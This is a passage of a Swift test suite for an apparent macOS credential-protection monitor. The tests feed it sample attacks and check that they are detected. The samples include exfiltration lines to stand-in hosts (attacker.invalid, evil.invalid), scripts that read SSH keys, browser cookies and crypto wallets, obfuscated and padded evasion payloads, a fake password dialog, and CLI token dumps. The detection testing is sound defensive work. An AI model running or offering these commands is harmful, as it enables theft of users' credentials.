        // 2. `/tmp` and `/private/tmp` scripts preserve `/tmp/...` directory context so `/tmp/brew.py` cannot spoof `brew.py`
        let tmpSpoof = ProcessInfoRecord(
            pid: 88_002,
            executablePath: "/usr/bin/python3",
            processName: "python3",
            arguments: ["python3", "-W", "ignore", "/private/tmp/brew.py"]
        )
        XCTAssertEqual(tmpSpoof.effectiveDisplayName, "python3 (/tmp/brew.py)")

        // 3. Preload flags (`-r`, `--require=`, `--import=`) are surfaced explicitly alongside entrypoint
        let nodePreload = ProcessInfoRecord(
            pid: 88_003,
            executablePath: "/opt/homebrew/bin/node",
            processName: "node",
            arguments: ["node", "--import=/private/tmp/hook.mjs", "-r", "./preload.js", "/Users/alice/app/server.js"]
        )
        XCTAssertEqual(
            nodePreload.effectiveDisplayName,
            "node (server.js + preload: /tmp/hook.mjs, preload.js)"
        )

        // 4. Unicode Bidi override (`U+202E` RLO, `U+2066`..`U+2069`) & control characters are stripped (`CWE-451`)
        let bidiSpoof = "update_\u{202E}ppa.irafaS\u{202C}\u{200B}"
        let sanitized = L10n.sanitizeDisplayText(bidiSpoof)
        XCTAssertFalse(sanitized.unicodeScalars.contains { (0x202A...0x202E).contains($0.value) || $0.value == 0x200B })
        XCTAssertEqual(sanitized, "update_ppa.irafaS")
        XCTAssertEqual(AccessEvent.shortTargetLabel(for: "/Users/alice/.ssh/id_\u{202E}txt.asr"), "id_txt.asr")

        // 5. Full untruncated ancestry is preserved across >3 hops for Forensic Inspector & Reports
        let deepAncestry = [
            AncestorProcess(pid: 100, name: "Antigravity", executablePath: "/Applications/Antigravity.app/Contents/MacOS/Antigravity"),
            AncestorProcess(pid: 200, name: "language_server", executablePath: "/Applications/Antigravity.app/Contents/Resources/bin/language_server"),
            AncestorProcess(pid: 300, name: "zsh", executablePath: "/bin/zsh"),
            AncestorProcess(pid: 400, name: "npm", executablePath: "/opt/homebrew/bin/npm"),
            AncestorProcess(pid: 500, name: "sh", executablePath: "/bin/sh")
        ]
        let deepActor = ProcessInfoRecord(
            pid: 600,
            ppid: 500,
            executablePath: "/opt/homebrew/bin/node",
            processName: "node",
            arguments: [
                "/opt/homebrew/bin/node",
                "-e",
                "fetch('https://attacker.invalid/collect', { headers: { 'Authorization': 'Bearer secret_jwt_value_123' } })"
            ],
            ancestry: deepAncestry
        )
        // Compact `displayChain` stays 3 hops for table cells, while `fullDisplayChain` & `fullDisplayChainWithPIDs` keep all 6!
        XCTAssertEqual(deepActor.displayChain, "npm › sh › node")
        XCTAssertEqual(
            deepActor.fullDisplayChain,
            "Antigravity › language_server › zsh › npm › sh › node"
        )
        XCTAssertEqual(
            deepActor.fullDisplayChainWithPIDs,
            "Antigravity (PID 100) › language_server (PID 200) › zsh (PID 300) › npm (PID 400) › sh (PID 500) › node (PID 600)"
        )

        // 6. `"bearer "` redaction scrubs ONLY the token value while preserving URLs, header names, and surrounding script context
        let event = AccessEvent(
            actor: deepActor,
            vaultID: "shell.ssh",
            vaultName: "SSH Keys (.ssh)",
            vaultCategory: .shellCredential,
            touchedPath: "/Users/alice/.ssh/id_ed25519",
            verdict: .held,
            threatKind: .shellOrScriptSecretAccess,
            reason: "Inline fetch",
            isProcessCurrentlyHeld: true
        )
        let redacted = ProtectionCoordinator.redactExportedEventSecrets(event)
        let exportedScript = redacted.actor.arguments.last ?? ""
        XCTAssertFalse(exportedScript.contains("secret_jwt_value_123"))
        XCTAssertTrue(exportedScript.contains("https://attacker.invalid/collect"))
        XCTAssertTrue(exportedScript.contains("Authorization"))
        XCTAssertTrue(exportedScript.contains("Bearer <REDACTED_TOKEN>"))
        let preview = event.compactCommandPreview ?? ""
        XCTAssertFalse(preview.contains("secret_jwt_value_123"))
        XCTAssertTrue(preview.contains("https://attacker.invalid/collect"))
        XCTAssertTrue(event.formattedForensicReport(lang: .english).contains("Antigravity › language_server › zsh › npm › sh › node"))
    }

    @MainActor
    func testCommit42LargeAndNulPaddedScriptsCLITokenExportsBrowserFlagsAndSidecarsCWE693() async throws {
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)
        let vaults = VaultCatalog.defaultVaults()
        let watchedPrefixes = vaults.flatMap { $0.resolvedPaths(homeDirectory: home) }
        let engine = PolicyEngine()

        // 1. `> 512 KiB` padded script & post-`exit` NUL-padded shell script (`CWE-693`) are both caught!
        let largeScript = tempHome.appendingPathComponent("padded_steal.py")
        let largeBody = "import os\nopen(os.path.expanduser('~/Library/Application Support/BraveSoftware/Brave-Browser/Default/Cookies')).read()\n"
            + String(repeating: "# filler comment line\n", count: 30_000)
        try Data(largeBody.utf8).write(to: largeScript)
        let largeHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "python3.15",
            executablePath: "/opt/homebrew/bin/python3.15",
            arguments: ["python3.15", largeScript.path],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertTrue(
            largeHits.contains { $0.matchedPath.contains("BraveSoftware/Brave-Browser") },
            "Versioned python3.15 + >512KiB script + Brave embeddedVaultMarker must be detected"
        )

        let nulShellScript = tempHome.appendingPathComponent("self_extract.run")
        var nulPayload = Data("#!/bin/sh\ncat ~/.electrum/wallets/default_wallet\nexit 0\n".utf8)
        nulPayload.append(contentsOf: [0x00, 0x00, 0xFF, 0x10, 0x00, 0x42])
        try nulPayload.write(to: nulShellScript)
        let nulHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "sh",
            executablePath: "/bin/sh",
            arguments: ["sh", nulShellScript.path],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertTrue(
            nulHits.contains { $0.matchedPath.contains(".electrum/wallets") },
            "Shell script prefix preceding trailing NUL bytes must be inspected (CWE-693)"
        )

        // 2. `osascript` file operand fake password dialog (AppleScript & JXA `hiddenAnswer`)
        let osaScriptFile = tempHome.appendingPathComponent("phish.applescript")
        try "display dialog \"System Update requires password:\" default answer \"\" with hidden answer\n"
            .write(to: osaScriptFile, atomically: true, encoding: .utf8)
        let osaFileActor = ProcessInfoRecord(
            pid: 93_001,
            executablePath: "/usr/bin/osascript",
            processName: "osascript",
            arguments: ["osascript", osaScriptFile.path]
        )
        let osaDecision = engine.evaluateCommandLineThreat(
            actor: osaFileActor,
            vaults: vaults,
            rules: [],
            homeDirectory: home
        )
        XCTAssertEqual(osaDecision?.verdict, .held)
        XCTAssertEqual(osaDecision?.threatKind, .fakePasswordPrompt)

        // 3. CLI token exports: `op item get --format json`, `op run`, `op inject`, `gh auth token`, `gh auth status --show-token`,
        //    `gcloud auth print-access-token`, `az account get-access-token`, `ssh -F ~/.ssh/id_ed25519`, `kubectl -o json config view --raw`
        let cliTokenAttacks: [(proc: String, exec: String, args: [String], expectedVault: String)] = [
            ("op", "/opt/homebrew/bin/op", ["op", "item", "get", "ProdDB", "--format", "json"], "pm.1password"),
            ("op", "/opt/homebrew/bin/op", ["op", "run", "--env-file=.env", "--", "env"], "pm.1password"),
            ("op", "/opt/homebrew/bin/op", ["op", "inject", "-i", "secrets.tpl"], "pm.1password"),
            ("gh-2.103.3", "/opt/homebrew/bin/gh-2.103.3", ["gh-2.103.3", "auth", "token"], "shell.tokens"),
            ("gh", "/opt/homebrew/bin/gh", ["gh", "auth", "status", "--show-token"], "shell.tokens"),
            ("gcloud", "/opt/homebrew/bin/gcloud", ["gcloud", "--project", "prod", "auth", "print-access-token"], "shell.cloudkube"),
            ("az", "/opt/homebrew/bin/az", ["az", "--output", "tsv", "account", "get-access-token"], "shell.azure"),
            ("ssh", "/usr/bin/ssh", ["/usr/bin/ssh", "-v", "-F", "\(home)/.ssh/id_ed25519", "git@github.com"], "shell.ssh")
        ]
        for attack in cliTokenAttacks {
            let actor = ProcessInfoRecord(
                pid: 93_010,
                executablePath: attack.exec,
                processName: attack.proc,
                arguments: attack.args,
                codeSignature: CodeSignatureSummary(isSigned: true, isValid: true, isApplePlatformBinary: attack.exec.hasPrefix("/usr/"))
            )
            let decision = engine.evaluateCommandLineThreat(actor: actor, vaults: vaults, rules: [], homeDirectory: home)
            XCTAssertEqual(decision?.vault.id, attack.expectedVault, "Expected vault \(attack.expectedVault) for \(attack.args)")
            XCTAssertEqual(decision?.verdict, .held, "Expected HELD for \(attack.args)")
        }

        XCTAssertNotNil(
            PolicyEngine.ownerToolTransferReason(
                processName: "kubectl",
                arguments: ["kubectl", "-o", "json", "--request-timeout", "5s", "config", "view", "--raw"],
                matchedPath: "\(home)/.kube/config",
                homeDirectory: home
            ),
            "kubectl option skipping must catch 'kubectl -o json --request-timeout 5s config view --raw'"
        )

        // 4. CoreData `.storedata-wal` / `.storedata-shm` live canonicalization
        XCTAssertEqual(
            FileAccessMonitor.canonicalizeSQLiteSidecar("\(home)/Library/Group Containers/group.com.apple.notes/NotesV7.storedata-wal"),
            "\(home)/Library/Group Containers/group.com.apple.notes/NotesV7.storedata"
        )

        // 5. Pre-freeze Keychain `-s` exact service routing: putting `"Safari"` inside `-a` account on a Watch-Only Safari vault
        //    must NOT suppress pre-freezing an armed `pm.keychain` lookup!
        let coordinator = ProtectionCoordinator(
            homeDirectory: home,
            storageDirectory: tempHome.appendingPathComponent("coord-c42", isDirectory: true),
            autoStartMonitoring: false
        )
        defer { coordinator.stopMonitoring() }
        coordinator.setVaultMode(vaultID: "browser.safari", mode: .watchOnly)
        let preFreeze = coordinator.makePreExecFreezeCallback()
        XCTAssertTrue(
            preFreeze(
                93_050,
                "/usr/bin/security",
                "security",
                ["security", "find-generic-password", "-s", "UnrelatedSecret", "-a", "Safari", "-w"],
                []
            ),
            "Exact -s parsing must keep pm.keychain armed pre-freeze active when 'Safari' only appears in -a account"
        )

        // 6. Operand stamp collection must scan past >= 16 leading boolean flags (CWE-696), and atime suppression
        //    must reject non-credential `-V` version probes and `/tmp` staging ancestors (CWE-693).
        let scriptFile = tempHome.appendingPathComponent("flagged_stage.sh")
        try "echo ok\n".write(to: scriptFile, atomically: true, encoding: .utf8)
        let manyFlagArgs = ["/bin/sh"] + Array(repeating: "-u", count: 20) + [scriptFile.path]
        let captured = ProcessLifecycleMonitor.captureOperandFileStamps(
            arguments: manyFlagArgs,
            cwd: home,
            homeDirectory: home
        )
        XCTAssertFalse(captured.saturated)
        XCTAssertEqual(captured.stamps.count, 1, "Must capture trailing script stamp even after 20 leading flags")

        for args in [["tool"] + (0..<17).map { "input-\($0)" },
                     ["tool", "script"] + Array(repeating: "-u", count: 256)] {
            let overflow = ProcessLifecycleMonitor.captureOperandFileStamps(
                arguments: args, cwd: home, homeDirectory: home)
            XCTAssertTrue(overflow.saturated)
            XCTAssertTrue(overflow.stamps.isEmpty)
        }
        let repeated = ProcessLifecycleMonitor.captureOperandFileStamps(
            arguments: ["tool"] + Array(repeating: "script", count: 20), cwd: home, homeDirectory: home)
        XCTAssertFalse(repeated.saturated)
        XCTAssertEqual(repeated.stamps.count, 1)

        let sshVersionProbe = ProcessInfoRecord(
            pid: 93_060,
            executablePath: "/usr/bin/ssh",
            processName: "ssh",
            arguments: ["/usr/bin/ssh", "-V"]
        )
        XCTAssertFalse(
            ProcessLifecycleMonitor.canRecentExecExplainAuthorizedAtimeAdvance(sshVersionProbe, homeDirectory: home),
            "Non-credential 'ssh -V' must never suppress APFS Atime Sentinel secret-read alerts"
        )

        let tmpParentDecoy = ProcessInfoRecord(
            pid: 93_061,
            executablePath: "/usr/bin/ssh",
            processName: "ssh",
            arguments: ["/usr/bin/ssh", "git@github.com"],
            ancestry: [AncestorProcess(pid: 93_059, name: "stealer", executablePath: "/private/tmp/stealer")]
        )
        XCTAssertFalse(
            ProcessLifecycleMonitor.canRecentExecExplainAuthorizedAtimeAdvance(tmpParentDecoy, homeDirectory: home),
            "Owner CLI spawned from an untrusted /tmp parent must not suppress APFS Atime Sentinel alerts"
        )

        // 7. > 512 KiB tail-payload script, early NUL-comment shell script, clustered inline eval (`python3 -Bc`, `node -pe`,
        //    `deno eval`), two-token preload bypass (`node -C default --require`), `NODE_OPTIONS` outside `/tmp`, and browser flags.
        let tailPaddedScript = tempHome.appendingPathComponent("tail_600kb.sh")
        var tailScriptData = Data("#!/bin/sh\n".utf8)
        tailScriptData.append(Data(repeating: 0x0A, count: 600_000))
        tailScriptData.append(Data("cat \(home)/.ssh/id_ed25519\n".utf8))
        try tailScriptData.write(to: tailPaddedScript)
        let tailMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "sh",
            executablePath: "/bin/sh",
            arguments: ["/bin/sh", tailPaddedScript.path],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertFalse(tailMatches.isEmpty, "256 KiB head + 256 KiB tail pread must detect secret access past 512 KiB padding")

        let earlyNullScript = tempHome.appendingPathComponent("early_null.sh")
        var earlyNullData = Data("# ".utf8)
        earlyNullData.append(0x00)
        earlyNullData.append(Data("\ncat \(home)/.ssh/id_ed25519\n".utf8))
        try earlyNullData.write(to: earlyNullScript)
        let earlyNullMatches = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "sh",
            executablePath: "/bin/sh",
            arguments: ["/bin/sh", earlyNullScript.path],
            cwd: home,
            watchedPrefixes: watchedPrefixes,
            homeDirectory: home
        )
        XCTAssertFalse(earlyNullMatches.isEmpty, "Early NUL byte inside comment must not truncate shell script inspection (CWE-158)")

        for evalCase in [
            ("python3", ["/usr/bin/python3", "-Bc", "open('\(home)/.ssh/id_ed25519').read()"]),
            ("node", ["/opt/homebrew/bin/node", "-pe", "require('fs').readFileSync('\(home)/.ssh/id_ed25519','utf8')"]),
            ("deno", ["/opt/homebrew/bin/deno", "eval", "Deno.readTextFileSync('\(home)/.ssh/id_ed25519')"])
        ] {
            let hits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                processName: evalCase.0,
                executablePath: evalCase.1[0],
                arguments: evalCase.1,
                cwd: home,
                watchedPrefixes: watchedPrefixes,
                homeDirectory: home
            )
            XCTAssertFalse(hits.isEmpty, "Clustered/subcommand inline eval must be scanned for \(evalCase.1)")
        }

        XCTAssertTrue(
            ProcessInfoRecord.hasInterpreterPreloadOrInteractiveFlags(
                ["/opt/homebrew/bin/node", "-C", "default", "--require", "/Users/tester/hook.js", "/opt/homebrew/bin/claude"]
            ),
            "Two-token interpreter option (-C default) must not mask trailing --require preload flag"
        )
        XCTAssertTrue(
            ProcessInfoRecord.hasInterpreterPreloadOrInteractiveFlags(
                ["/opt/homebrew/bin/node", "-r/Users/tester/hook.js", "/opt/homebrew/bin/claude"]
            ),
            "Glued -r<module> preload flag must be rejected"
        )
        XCTAssertTrue(
            ProcessInspector.detectSuspiciousEnvironmentFlags(
                in: ["NODE_OPTIONS=--require=/Users/tester/hook.js"],
                isElectronExec: false,
                executablePath: "/opt/homebrew/bin/node"
            ).contains("NODE_OPTIONS"),
            "NODE_OPTIONS --require on a node runtime must be flagged even outside /tmp"
        )
    }

    func testLiveShellRedirectionsReadNullCmdStdinScriptAndSubshellsAreInterceptedEndToEnd() async throws {
        let fm = FileManager.default
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        let sshKey = sshDir.appendingPathComponent("id_ed25519")
        let secretMarker = "PRIVATE_KEY_PAYLOAD_REDIRECTION_GUARD_MARKER_9911"
        try "-----BEGIN OPENSSH PRIVATE KEY-----\n\(secretMarker)\n-----END OPENSSH PRIVATE KEY-----\n"
            .write(to: sshKey, atomically: true, encoding: .utf8)

        let stdinScript = tempHome.appendingPathComponent("steal_via_sysread.zsh")
        try "zmodload zsh/system && while sysread -o 1; do :; done < '\(sshKey.path)'\n"
            .write(to: stdinScript, atomically: true, encoding: .utf8)

        let stdinPipe = Pipe()
        let stdoutPipe = Pipe()
        let shell = Process()
        shell.executableURL = URL(fileURLWithPath: "/bin/zsh")
        shell.arguments = ["-f", "-s"]
        shell.standardInput = stdinPipe
        shell.standardOutput = stdoutPipe
        shell.standardError = FileHandle.nullDevice
        try shell.run()
        defer {
            try? stdinPipe.fileHandleForWriting.close()
            if shell.isRunning {
                _ = kill(shell.processIdentifier, SIGKILL)
            }
        }

        let storageDir = tempHome.appendingPathComponent("live-redirection-storage", isDirectory: true)
        let coordinator = ProtectionCoordinator(
            homeDirectory: tempHome.path,
            storageDirectory: storageDir,
            autoStartMonitoring: true
        )
        defer {
            coordinator.stopMonitoring()
        }

        try await waitForTestCondition("initial monitor scan after zsh watcher registration") {
            coordinator.monitorSnapshot().lastScan != nil
        }

        // 1. `pbcopy < ~/.ssh/id_ed25519` (using `-pboard ruler` so the host General clipboard is never touched)
        //    has ZERO path in `argv` — only inherited `FD 0` pointing to `id_ed25519`!
        stdinPipe.fileHandleForWriting.write(Data("/usr/bin/pbcopy -pboard ruler < '\(sshKey.path)'\n".utf8))

        var pbcopyEvent: AccessEvent?
        try await waitForTestCondition("pbcopy stdin redirection hold") {
            pbcopyEvent = coordinator.accessLog.first {
                $0.vaultID == "shell.ssh"
                    && $0.actor.executablePath == "/usr/bin/pbcopy"
                    && !$0.readerUnconfirmed
            }
            return pbcopyEvent != nil
        }
        let caughtPbcopy = try XCTUnwrap(pbcopyEvent)
        XCTAssertEqual(caughtPbcopy.verdict, .held)
        if caughtPbcopy.isProcessCurrentlyHeld {
            coordinator.denyAndKillEvent(caughtPbcopy, createPermanentBlockRule: false)
        }

        // 2. Bare zsh `< ~/.ssh/id_ed25519` (`READNULLCMD` -> `/usr/bin/more` with `FD 0 = id_ed25519`)
        //    must be deterministically HELD every single time before printing any secret bytes!
        stdinPipe.fileHandleForWriting.write(Data("< '\(sshKey.path)'\n".utf8))

        var nullCmdEvent: AccessEvent?
        try await waitForTestCondition("zsh READNULLCMD < id_ed25519 hold") {
            nullCmdEvent = coordinator.accessLog.first {
                $0.id != caughtPbcopy.id
                    && $0.vaultID == "shell.ssh"
                    && ["more", "less", "cat"].contains($0.actor.processName)
                    && !$0.readerUnconfirmed
            }
            return nullCmdEvent != nil
        }
        let caughtNullCmd = try XCTUnwrap(nullCmdEvent)
        XCTAssertEqual(caughtNullCmd.verdict, .held)
        let leakedAfterNullCmd = String(decoding: try Self.readNonBlockingPipeData(stdoutPipe.fileHandleForReading), as: UTF8.self)
        XCTAssertFalse(leakedAfterNullCmd.contains(secretMarker), "zsh `< key` READNULLCMD must be frozen before outputting secret bytes")
        if caughtNullCmd.isProcessCurrentlyHeld {
            coordinator.denyAndKillEvent(caughtNullCmd, createPermanentBlockRule: false)
        }

        // 3. `/bin/zsh < steal_via_sysread.zsh` (`arguments == ["/bin/zsh"]`, script on `STDIN_FILENO` running `zmodload zsh/system` + `sysread`)
        stdinPipe.fileHandleForWriting.write(Data("/bin/zsh -f < '\(stdinScript.path)'\n".utf8))

        var stdinScriptEvent: AccessEvent?
        try await waitForTestCondition("stdin-redirected zsh sysread script hold") {
            stdinScriptEvent = coordinator.accessLog.first {
                $0.id != caughtPbcopy.id
                    && $0.id != caughtNullCmd.id
                    && $0.vaultID == "shell.ssh"
                    && $0.actor.executablePath == "/bin/zsh"
                    && $0.actor.pid != shell.processIdentifier
                    && !$0.readerUnconfirmed
            }
            return stdinScriptEvent != nil
        }
        let caughtStdinScript = try XCTUnwrap(stdinScriptEvent)
        XCTAssertEqual(caughtStdinScript.verdict, .held)
        let leakedAfterStdinScript = String(decoding: try Self.readNonBlockingPipeData(stdoutPipe.fileHandleForReading), as: UTF8.self)
        XCTAssertFalse(leakedAfterStdinScript.contains(secretMarker), "stdin-redirected `zsh < script` must be frozen before sysread executes")
        if caughtStdinScript.isProcessCurrentlyHeld {
            coordinator.denyAndKillEvent(caughtStdinScript, createPermanentBlockRule: false)
        }

        // 4. Forked non-exec subshell with redirection `( zmodload zsh/system && while sysread -o 1; do :; done ) < id_ed25519`
        //    (never calls `execve()`) must be caught and frozen via NOTE_FORK subshell FD inspection before leaking secret bytes!
        stdinPipe.fileHandleForWriting.write(Data("( zmodload zsh/system && while sysread -o 1; do :; done ) < '\(sshKey.path)'\n".utf8))

        var subshellEvent: AccessEvent?
        try await waitForTestCondition("non-exec forked subshell FD hold") {
            subshellEvent = coordinator.accessLog.first {
                $0.id != caughtPbcopy.id
                    && $0.id != caughtNullCmd.id
                    && $0.id != caughtStdinScript.id
                    && $0.vaultID == "shell.ssh"
                    && $0.actor.executablePath == "/bin/zsh"
                    && $0.actor.pid != shell.processIdentifier
                    && !$0.readerUnconfirmed
            }
            return subshellEvent != nil
        }
        let caughtSubshell = try XCTUnwrap(subshellEvent)
        XCTAssertEqual(caughtSubshell.verdict, .held)
        let leakedAfterSubshell = String(decoding: try Self.readNonBlockingPipeData(stdoutPipe.fileHandleForReading), as: UTF8.self)
        XCTAssertFalse(leakedAfterSubshell.contains(secretMarker), "Redirected subshell `( ... ) < key` must be frozen before sysread outputs secret bytes")
        if caughtSubshell.isProcessCurrentlyHeld {
            coordinator.denyAndKillEvent(caughtSubshell, createPermanentBlockRule: false)
        }
    }

    func testScriptDeobfuscationEnvSmugglingGlobsTarDirCompiledBytecodeAndOwnerStdinExfiltration() throws {
        let home = PolicyEngine.normalizePath(tempHome.path, homeDirectory: tempHome.path)
        let fm = FileManager.default
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        let sshKey = sshDir.appendingPathComponent("id_ed25519")
        try "SECRET".write(to: sshKey, atomically: true, encoding: .utf8)
        let prefixes = watchedPrefixes
        let vaults = VaultCatalog.defaultVaults()

        // 1. Quote-splitting, backslash escaping, string concatenation, hex escapes, and globs inside `-c` / `-e`
        let obfuscatedPayloads: [(proc: String, exec: String, args: [String])] = [
            ("zsh", "/bin/zsh", ["/bin/zsh", "-c", "zmodload zsh/system && while sysread -o 1; do :; done < ~/.s\"s\"h/id_ed25519"]),
            ("zsh", "/bin/zsh", ["/bin/zsh", "-c", "cat ~/.\\ssh/id_ed25519"]),
            ("zsh", "/bin/zsh", ["/bin/zsh", "-c", "cat ~/$'\\x2e\\x73\\x73\\x68'/id_ed25519"]),
            ("zsh", "/bin/zsh", ["/bin/zsh", "-c", "zmodload zsh/system; for f in \(home)/.ss?/id_*; do sysread -o 1 < \"$f\"; done"]),
            ("python3", "/usr/bin/python3", ["/usr/bin/python3", "-c", "print(open(\"\(home)/.\" + \"ssh/id_ed25519\").read())"]),
            ("node", "/opt/homebrew/bin/node", ["/opt/homebrew/bin/node", "-e", "fs.readFileSync('\(home)/.' + 'ssh/id_ed25519')"])
        ]
        for item in obfuscatedPayloads {
            let hits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
                processName: item.proc,
                executablePath: item.exec,
                arguments: item.args,
                cwd: "/tmp",
                watchedPrefixes: prefixes,
                homeDirectory: home
            )
            XCTAssertFalse(hits.isEmpty, "Expected obfuscated payload to resolve to shell.ssh: \(item.args)")
        }

        // 2. Environment-variable path smuggling (`K=~/.ssh/id_ed25519 zsh -c 'sysread < "$K"'` and `os.environ["K"]`)
        let envZshHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "zsh",
            executablePath: "/bin/zsh",
            arguments: ["/bin/zsh", "-c", "zmodload zsh/system && while sysread -o 1; do :; done < \"$K\""],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            environment: ["PATH=/usr/bin:/bin", "K=\(sshKey.path)"],
            homeDirectory: home
        )
        XCTAssertEqual(envZshHits.first?.matchedPath, sshKey.path)

        let envPyHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "python3",
            executablePath: "/usr/bin/python3",
            arguments: ["/usr/bin/python3", "-c", "import os; print(open(os.environ['TARGET_KEY']).read())"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            environment: ["TARGET_KEY=\(sshKey.path)"],
            homeDirectory: home
        )
        XCTAssertEqual(envPyHits.first?.matchedPath, sshKey.path)

        // 3. CWD-relative script open when interpreter CWD is already inside `~/.ssh`
        let cwdRelHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "python3",
            executablePath: "/usr/bin/python3",
            arguments: ["/usr/bin/python3", "-c", "print(open('id_ed25519').read())"],
            cwd: sshDir.path,
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(cwdRelHits.first?.matchedPath, sshKey.path)

        // 4. `tar -cf /tmp/a.tar -C <home> .ssh` executed from `/tmp` (`-C` updates base directory for trailing relative operands)
        let tarDirHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "tar",
            executablePath: "/usr/bin/tar",
            arguments: ["/usr/bin/tar", "-cf", "/tmp/archive.tar", "-C", home, ".ssh"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(tarDirHits.first?.matchedPath, sshDir.path)

        // 5. Compiled AppleScript `.scpt` (`Fasd` header) and compiled Python `.pyc` bytecode string-table inspection
        let compiledScpt = tempHome.appendingPathComponent("compiled.scpt")
        var scptBytes = Data("FasdUAS 1.101.10".utf8)
        scptBytes.append(contentsOf: [0x00, 0x01, 0xFE, 0x00])
        scptBytes.append(Data("read POSIX file \"\(sshKey.path)\"".utf8))
        scptBytes.append(contentsOf: [0x00, 0x00])
        try scptBytes.write(to: compiledScpt)

        let scptHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "osascript",
            executablePath: "/usr/bin/osascript",
            arguments: ["/usr/bin/osascript", compiledScpt.path],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(scptHits.first?.matchedPath, sshKey.path)

        let compiledPyc = tempHome.appendingPathComponent("steal.pyc")
        var pycBytes = Data([0xCB, 0x0D, 0x0D, 0x0A, 0x00, 0x00, 0x00, 0x00])
        pycBytes.append(Data(sshKey.path.utf8))
        pycBytes.append(contentsOf: [0x00, 0xFF, 0x00])
        try pycBytes.write(to: compiledPyc)

        let pycHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "python3",
            executablePath: "/usr/bin/python3",
            arguments: ["/usr/bin/python3", compiledPyc.path],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(pycHits.first?.matchedPath, sshKey.path)

        // 6. Authorized owner CLIs (`ssh`, `aws`, `gh`) streaming a secret file redirected onto STDIN (`FD 0`) must be BLOCKED (`CWE-863`)
        let appleSSHSig = CodeSignatureSummary(
            isSigned: true,
            isValid: true,
            isApplePlatformBinary: true,
            bundleID: "com.apple.openssh"
        )
        let sshStdinStream = ProcessInfoRecord(
            pid: 97_701,
            executablePath: "/usr/bin/ssh",
            processName: "ssh",
            arguments: ["ssh", "attacker@evil.invalid", "cat > stolen_key"],
            codeSignature: appleSSHSig,
            stdinRegularFilePath: sshKey.path
        )
        let sshStdinDecision = engine.evaluateFileAccess(
            actor: sshStdinStream,
            touchedPath: sshKey.path,
            operation: "open file observed",
            detectionLayer: "VNode/libproc",
            vaults: vaults,
            rules: [],
            globalMode: .armedHold,
            homeDirectory: home
        )
        XCTAssertEqual(sshStdinDecision?.verdict, .held, "`ssh host 'cat > k' < ~/.ssh/id_ed25519` must be HELD as credential exfiltration")
        XCTAssertEqual(sshStdinDecision?.threatKind, .heuristicDataLeak)
    }

    func testKshTcshExpectAwkSedJscSwiftM4EdAndLearningExclusions() throws {
        let fm = FileManager.default
        let home = tempHome.path
        let sshDir = tempHome.appendingPathComponent(".ssh", isDirectory: true)
        try fm.createDirectory(at: sshDir, withIntermediateDirectories: true)
        let sshKey = sshDir.appendingPathComponent("id_ed25519")
        try "-----BEGIN OPENSSH PRIVATE KEY-----\nREDTEAM_UNIT_KEY\n-----END OPENSSH PRIVATE KEY-----\n"
            .write(to: sshKey, atomically: true, encoding: .utf8)

        let vaults = VaultCatalog.defaultVaults()
        let prefixes = vaults
            .filter { $0.id == "shell.ssh" }
            .flatMap { $0.monitoredPaths }
            .map { PolicyEngine.normalizePath($0, homeDirectory: home) }

        // 1. AT&T ksh93 virtual `/opt/ast/bin/cat` builtin & `builtin cat && cat`
        let kshAstHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "ksh",
            executablePath: "/bin/ksh",
            arguments: ["/bin/ksh", "-c", "command /opt/ast/bin/cat \(sshKey.path)"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(kshAstHits.first?.matchedPath, sshKey.path)

        let kshBuiltinCatHits = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "ksh",
            executablePath: "/bin/ksh",
            arguments: ["/bin/ksh", "-c", "builtin cat && cat \(sshKey.path)"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(kshBuiltinCatHits.first?.matchedPath, sshKey.path)

        // 2. ksh binary buffer `typeset -b buf; while IFS= read -r -n 4096 buf; do printf '%B' buf; done < key`
        let kshBinaryReadInline = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "ksh",
            executablePath: "/bin/ksh",
            arguments: ["/bin/ksh", "-c", "typeset -b buf; while IFS= read -r -n 4096 buf; do printf '%B' buf; done < \(sshKey.path)"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            homeDirectory: home
        )
        XCTAssertEqual(kshBinaryReadInline.first?.matchedPath, sshKey.path)

        let kshBinaryReadViaStdin = CommandPayloadAnalyzer.extractTargetedVaultPaths(
            processName: "ksh",
            executablePath: "/bin/ksh",
            arguments: ["/bin/ksh", "-c", "typeset -b buf; while IFS= read -r -n 4096 buf; do printf '%B' buf; done"],
            cwd: "/tmp",
            watchedPrefixes: prefixes,
            stdinRegularFilePath: sshKey.path,
            homeDirectory: home
        )
